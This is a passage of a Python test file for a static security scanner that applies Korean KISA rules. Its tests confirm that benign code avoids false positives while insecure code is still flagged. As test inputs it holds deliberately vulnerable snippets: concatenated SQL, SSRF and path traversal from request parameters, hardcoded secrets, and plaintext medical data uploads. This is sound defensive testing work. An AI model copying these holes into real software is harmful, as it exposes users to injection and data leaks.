        'print(f"  주소     : http://{host}:{port}")',
        'homepage="http://w3af.org",',
        'if dep.tag in ("{http://maven.apache.org/POM/4.0.0}dependency",):',
        'PATTERNS = [r"http://\\S+", r"https://\\S+"]',
    ])
    def test_metadata_urls_are_not_plaintext_traffic(self, engine, code):
        assert self.R not in scan(engine, code, "python", "meta.py")

    def test_plaintext_endpoint_is_still_reported(self, engine):
        assert self.R in scan(engine, 'requests.get("http://api.example.com/v1/users")',
                              "python", "api.py")


class TestLogPiiKeyLabel:
    """N5. KR-GOV-KISA-LOG-PII-001 — 상태 신고와 피드 키는 비밀값 노출이 아니다."""

    R = "KR-GOV-KISA-LOG-PII-001"

    @pytest.mark.parametrize("code", [
        'logger.warning("KISA [%s] 수집 실패: %s", key, e)',
        'logger.info(f"NVD 클라이언트 초기화 (API Key: {\'있음\' if api_key else \'없음\'})")',
        'logger.info(f"API Key: {\'있음\' if api_key else \'없음\'}")',
    ])
    def test_presence_report_and_feed_key_are_not_leaks(self, l1, code):
        assert self.R not in l1_ids(l1, code, "a.py")

    def test_password_value_in_log_is_still_reported(self, l1):
        assert self.R in l1_ids(l1, 'logger.info("user password", password)', "a.py")


class TestSecretPlaceholder:
    """N6. KR-GOV-KISA-2-05-PLAINTEXT-001 · ULTRA-AUTH-001 — 안내문 자리표시자."""

    def test_setup_instruction_placeholder_is_not_a_secret(self, l1, engine):
        code = '"export VT_API_KEY=\'your_key\' 설정 후 "'
        assert "KR-GOV-KISA-2-05-PLAINTEXT-001" not in l1_ids(l1, code, "a.py")
        assert "ULTRA-AUTH-001" not in scan(engine, 'API_KEY = "your_virustotal_api_key"', "python", "a.py")

    def test_example_aws_key_is_not_a_live_credential(self, l1):
        assert "KR-GOV-KISA-2-05-PLAINTEXT-001" not in l1_ids(
            l1, 'AWS_SECRET_ACCESS_KEY = "AKIAIOSFODNN7EXAMPLE"', "a.py")

    def test_real_looking_key_is_still_reported(self, l1, engine):
        assert "KR-GOV-KISA-2-05-PLAINTEXT-001" in l1_ids(
            l1, 'API_KEY = "a9f3c1e7b24d8f6a1c0e5b3d7f2a4c8e91b6d0"', "a.py")
        assert "ULTRA-AUTH-001" in scan(engine, 'password = "hunter2hunter2"', "python", "a.py")


class TestSbomRequirementFile:
    """N7. SBOM-NO-LOCKFILE — `-r requirements.txt` 는 잠금 파일을 쓰는 설치다."""

    R = "SBOM-NO-LOCKFILE"

    def test_requirements_install_is_not_unpinned(self, new_rules):
        assert not scan_rule(new_rules, self.R,
                             "RUN pip install --prefix=/install -r requirements-core.txt -q",
                             "Dockerfile", "iac")

    def test_bare_pip_install_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.R, "run: pip install pyflakes", ".github/workflows/ci.yml", "iac")


class TestParameterizedQuery:
    """N8. ULTRA-GOV-003 — `WHERE cve_id=?` 바인딩 쿼리는 접근통제 결함이 아니다."""

    R = "ULTRA-GOV-003"

    def test_parameterized_record_query_is_clean(self, engine):
        code = 'cur = conn.execute("SELECT * FROM vex_records WHERE cve_id=? LIMIT 1", (cve_id,))'
        assert self.R not in scan(engine, code, "python", "cve_db.py")

    def test_concatenated_record_query_is_still_reported(self, engine):
        code = 'cur = conn.execute("SELECT * FROM records WHERE id=" + user_id)'
        assert self.R in scan(engine, code, "python", "records.py")


class TestFileEventLog:
    """N9. ULTRA-AWS-003 — `event.src_path`(파일 이벤트)는 개인정보가 아니다."""

    R = "ULTRA-AWS-003"

    def test_file_watch_event_is_clean(self, engine):
        assert self.R not in scan(engine, 'logger.info("[Watch] 변경 감지: %s", event.src_path)',
                                  "python", "scheduler.py")

    def test_event_payload_is_still_reported(self, engine):
        assert self.R in scan(engine, 'logger.info("payload %s", event["password"])', "python", "h.py")


class TestSsrfKeywordArg:
    """N10. ULTRA-SSRF-001 — `params=` 키워드 인자는 사용자 입력 URL 이 아니다."""

    R = "ULTRA-SSRF-001"

    def test_constant_url_with_params_is_clean(self, engine):
        assert self.R not in scan(engine, 'resp = requests.get(EPSS_API_URL, params={"cve": cve_id}, timeout=10)',
                                  "python", "epss.py")

    def test_request_controlled_url_is_still_reported(self, engine):
        assert self.R in scan(engine, "r = requests.get(request.args['url'])", "python", "proxy.py")


class TestXmlParserScope:
    """N11. ULTRA-FW-004 — 표준 라이브러리 ElementTree 는 외부 엔티티를 확장하지 않는다."""

    R = "ULTRA-FW-004"

    def test_elementtree_parse_is_clean(self, engine):
        code = 'import xml.etree.ElementTree as ET\ntree = ET.parse(path)\n'
        assert self.R not in scan(engine, code, "python", "sca.py")

    def test_lxml_parse_is_still_reported(self, engine):
        code = 'import lxml.etree as ET\ntree = ET.parse(path)\n'
        assert self.R in scan(engine, code, "python", "sca.py")


class TestErrorInfoHttpScope:
    """N12. KR-GOV-KISA-4-01-ERROR-INFO — CLI 수집기의 `return str(e)` 는 HTTP 응답이 아니다."""

    R = "KR-GOV-KISA-4-01-ERROR-INFO"

    def test_cli_module_return_is_clean(self, new_rules):
        code = 'def collect():\n    try:\n        return gather()\n    except Exception as e:\n        return {"error": str(e)}\n'
        assert not scan_rule(new_rules, self.R, code, "collector.py", "python")

    def test_api_module_return_is_still_reported(self, new_rules):
        code = ('from fastapi import FastAPI\napp = FastAPI()\n\n'
                '@app.get("/x")\n'
                'def x():\n'
                '    try:\n        return gather()\n'
                '    except Exception as e:\n        return {"error": str(e)}\n')
        assert scan_rule(new_rules, self.R, code, "api_server.py", "python")


class TestWebSocketOriginScope:
    """N13. ULTRA-WEB-005 — 핸들러가 Origin 을 검사하면 통과, 클라이언트 생성자는 대상 아님."""

    R = "ULTRA-WEB-005"

    def test_handler_with_origin_check_is_clean(self, engine):
        code = ('@app.websocket("/ws")\n'
                'async def ws(websocket):\n'
                '    origin = websocket.headers.get("origin")\n'
                '    if origin not in ALLOWED_ORIGINS:\n'
                '        await websocket.close(code=1008)\n'
                '        return\n'
                '    await websocket.accept()\n')
        assert self.R not in scan(engine, code, "python", "api.py")

    def test_handler_without_origin_check_is_still_reported(self, engine):
        code = ('@app.websocket("/ws")\n'
                'async def ws(websocket):\n'
                '    await websocket.accept()\n')
        assert self.R in scan(engine, code, "python", "api.py")

    def test_browser_client_constructor_is_not_a_server_bug(self, engine):
        code = 'const ws = new WebSocket(`${proto}//${location.host}/ws/events`);'
        assert self.R not in scan(engine, code, "javascript", "dashboard.js")


class TestRound6RuleFixups:
    """O. 6차 재스캔 전 정리 — 전수 239저장소에서 드러난 규칙 결함 6종."""

    def test_path_traversal_ignores_urlopen_and_Open(self, engine):
        """`urlopen(`·`Open(true)` 의 `open(` 부분 문자열은 파일 접근이 아니다."""
        assert "ULTRA-FILE-002" not in scan(
            engine, 'o = urllib.request.urlopen(urllib.request.Request(url), timeout=30)',
            "python", "discover.py")
        assert "ULTRA-FILE-002" not in scan(
            engine, 'onClick={()=>{Open(true);setQuery("");}}', "javascript", "App.jsx")
        assert "ULTRA-FILE-002" in scan(
            engine, 'data = open(request.args["path"]).read()', "python", "files.py")

    def test_timing_attack_ignores_js_equality_operator(self, engine):
        """`streamToken === streamToken` 은 비교가 아니라 동등 연산자다."""
        assert "ULTRA-SC-CHAN-001" not in scan(
            engine, 'if (ev.streamToken === streamToken) return;', "javascript", "stream.js")
        assert "ULTRA-SC-CHAN-001" in scan(
            engine, 'if password == stored_password:', "python", "login.py")

    def test_env_assignment_requires_secret_name(self, engine):
        """`os.environ["RANKING_FORCE_ART"] = "1"` 은 시크릿 노출이 아니다."""
        assert "ULTRA-RT-001" not in scan(
            engine, 'os.environ["RANKING_FORCE_ART"] = "1"', "python", "run.py")
        assert "ULTRA-RT-001" in scan(
            engine, 'os.environ["PAYMENT_API_KEY"] = "live-9f3c1e7b24d8"', "python", "run.py")

    def test_overseas_transfer_requires_a_send_call(self, engine):
        """이중 언어 라벨(`transfer`, `Overseas transfer`)은 국외이전이 아니다."""
        assert "ULTRA-KR-006" not in scan(
            engine, '{ key: "transfer", ko: "국외 이전", en: "Overseas transfer", max: 14 },',
            "javascript", "aigate.js")
        assert "ULTRA-KR-006" in scan(
            engine, 'send_to_overseas(personal_data={"name": name, "email": email})',
            "python", "export.py")

    def test_consent_rule_ignores_prose(self, engine):
        """영어 산문(“the pasted register is read only inside the browser”)은 수집 코드가 아니다."""
        assert "ULTRA-GOV-006" not in scan(
            engine, '"register is read only inside the browser; any report or CSV "', "javascript", "i18n.js")
        assert "ULTRA-GOV-006" in scan(
            engine, 'cur.execute("INSERT INTO users (name, email) VALUES (?,?)", (n, e))',
            "python", "join.py")

    def test_rate_limit_is_a_file_signal(self, engine):
        """라우트마다 1건이 아니라, 제한 설정이 파일에 없을 때 첫 라우트 1건."""
        code = ("router.get('/a', handler);\n"
                "router.get('/b', handler);\n"
                "router.get('/c', handler);\n")
        rows = [f for f in engine.scan_text(code, "javascript", "api.js")
                if f["rule_id"] == "ULTRA-API-001"]
        assert len(rows) == 1
        with_limit = "app.use(rateLimit({ windowMs: 60000, max: 100 }));\n" + code
        assert not [f for f in engine.scan_text(with_limit, "javascript", "api.js")
                    if f["rule_id"] == "ULTRA-API-001"]

    def test_weak_hash_severity_matches_kisa_rule(self, engine):
        """같은 md5 줄이 Ultra 와 KISA 룰에서 서로 다른 심각도로 집계되면 안 된다."""
        rows = [f for f in engine.scan_text("h = hashlib.md5(data).hexdigest()", "python", "a.py")
                if f["rule_id"] == "ULTRA-CRYPTO-001"]
        assert rows and rows[0]["severity"] == "LOW"


class TestRound6SecondPass:
    """P. 재스캔 2차에서 남은 규칙 결함 2종."""

    def test_config_array_is_not_graphql_batching(self, engine):
        code = ("const THEMES = [\n"
                "  { label: '가족', query: '혼인', types: ['혼서'] },\n"
                "  { label: '임명', query: '관직', types: ['교지'] },\n"
                "];\n")
        assert "ULTRA-WEB-007" not in scan(engine, code, "javascript", "kakao.js")

    def test_graphql_batch_is_still_reported(self, engine):
        code = 'body = [{"query": "{ a }"}, {"query": "{ b }"}]  # __typename'
        assert "ULTRA-WEB-007" in scan(engine, code, "python", "gql.py")

    def test_diagnosis_state_variable_is_not_plaintext_medical_send(self, engine):
        assert "ULTRA-MED-KR-001" not in scan(
            engine, 'const diagnosis = await diagRes.json();', "javascript", "route.ts")
        assert "ULTRA-MED-KR-001" in scan(
            engine, 'patient_data = json.dumps(rec)\nrequests.post("http://clinic.example/upload", patient_data)',
            "python", "clinic.py")


class TestLogConfigHint:
    """Q. 설정 안내문(`… API_KEY 없음 — .env 를 확인하세요`)은 로그 노출이 아니다."""

    R = "KR-GOV-KISA-LOG-PII-001"

    def test_missing_key_warning_is_not_a_leak(self, l1):
        assert self.R not in l1_ids(l1, 'log.warning("ANTHROPIC_API_KEY 없음 — AI 기능 사용 불가. .env 파일을 확인하세요.")', "a.py")

    def test_key_value_in_log_is_still_reported(self, l1):
        assert self.R in l1_ids(l1, 'log.info(f"API Key: {api_key}")', "a.py")
